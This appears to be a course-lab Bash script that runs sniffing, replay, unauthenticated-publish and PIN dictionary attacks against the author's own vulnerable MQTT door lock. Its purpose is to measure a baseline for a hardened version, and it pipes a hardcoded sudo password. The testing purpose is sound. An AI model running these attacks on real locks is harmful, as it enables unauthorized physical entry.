#!/usr/bin/env bash
# baseline-v0.sh — v0 脆弱版基準測試（在 Kali 執行；僅限自有設備、隔離網段）
#
# 目的：對 v0 標靶執行與 verify-v1.sh 相同的攻擊情境，量測「未防禦」時的結果，
#       作為 v1 的對照組。每一項都對應攻防矩陣的一個 CWE 與 v1 的對應防禦。
#
#   B1  合法開鎖（明文 "unlock 0000"）            → 成功（基準可運作）
#   B2  竊聽 1883：從封包還原門鎖密碼              → 明文可見      CWE-319（v1: mTLS）
#   B3  重送同一則指令                            → 再次開鎖      CWE-294（v1: HMAC+計數器）
#   B4  無任何憑證 / 認證即發佈開鎖                → 成功          CWE-287（v1: mTLS）
#   B5  字典攻擊 + 無次數限制                      → 找出弱密碼    CWE-307/798/521（v1: 鎖定）
#
# 全部針對自有的門禁節點，在獨立隔離熱點上進行（課程 ACM code of ethics）。
set -uo pipefail
HOST="${BROKER:-localhost}"; PORT=1883
EV=/tmp/v0-events.log; CAP=/tmp/v0-cap.pcap

: > "$EV"
mosquitto_sub -h "$HOST" -p "$PORT" -t events/door-01 -t door/state -v > "$EV" &
SUB=$!
echo kali | sudo -S -p "" tcpdump -i any -U -w "$CAP" "tcp port $PORT" 2>/dev/null &
sleep 2

pub()   { mosquitto_pub -h "$HOST" -p "$PORT" -t door/cmd -m "$1"; }
ev()    { sleep "${1:-2}"; grep events/ "$EV" | tail -1 | sed -E 's/.*"event":"([^"]*)".*/裝置回報：\1/'; }
step()  { echo; echo "── $1"; }

step "B1 合法開鎖（明文 unlock 0000；請看 LED：亮 6 秒）"
pub "unlock 0000"; ev; sleep 6; pub "lock"; ev

step "B2 竊聽 1883：從已擷取封包還原門鎖密碼（CWE-319）"
sleep 1
PW=$(echo kali | sudo -S -p "" tcpdump -r "$CAP" -A "tcp port $PORT" 2>/dev/null | grep -oE 'unlock [0-9]+' | head -1)
if [ -n "$PW" ]; then echo "從明文封包還原出指令：「$PW」→ 門鎖密碼已外洩"; else echo "（未在封包中找到明文指令）"; fi

step "B3 重送：連送兩次完全相同的指令（CWE-294）"
pub "unlock 0000"; ev; sleep 1
echo "重送同一串位元組："; pub "unlock 0000"; ev
pub "lock" >/dev/null

step "B4 無憑證 / 無認證即發佈開鎖（CWE-287）"
echo "以匿名用戶端（未出示任何憑證）發佈開鎖指令"; pub "unlock 0000"; ev; pub "lock" >/dev/null

step "B5 字典攻擊 + 無次數限制（CWE-307 / 798 / 521）"
PINS="1234 0001 1111 2580 1212 7777 0007 1004 2000 4321 6969 9999 3333 5555 6666 1313 8888 4444 2222 0000"
n=0; t0=$(date +%s.%N); : > /tmp/v0-dict.log
mosquitto_sub -h "$HOST" -p "$PORT" -t events/door-01 > /tmp/v0-dict.log &
DSUB=$!; sleep 1
for pin in $PINS; do
  n=$((n+1)); pub "unlock $pin"; sleep 0.3
  if grep -q "unlock OK" /tmp/v0-dict.log; then
    t1=$(date +%s.%N)
    echo "第 $n 次嘗試（密碼 $pin）命中 → 開鎖成功"
    awk -v a="$t0" -v b="$t1" 'BEGIN{printf "耗時 %.1f 秒，期間無任何鎖定或延遲（對照 v1：第 5 次失敗即鎖定 30 秒）\n", b-a}'
    break
  fi
done
kill $DSUB 2>/dev/null; pub "lock" >/dev/null
[ "$pin" = "0000" ] && echo "字典含弱密碼 0000（v0 寫死），必然命中"

sleep 1; kill $SUB 2>/dev/null; echo kali | sudo -S -p "" pkill -INT tcpdump; sleep 1
step "竊聽總結"
TOTAL=$(echo kali | sudo -S -p "" tcpdump -r "$CAP" "tcp port $PORT" 2>/dev/null | wc -l)
PLAIN=$(echo kali | sudo -S -p "" tcpdump -r "$CAP" -A "tcp port $PORT" 2>/dev/null | grep -c "unlock")
printf "1883（v0 明文）：封包 %s 個，出現 \"unlock\" 明文 %s 次（對照 v1 mTLS：0 次）\n" "$TOTAL" "$PLAIN"
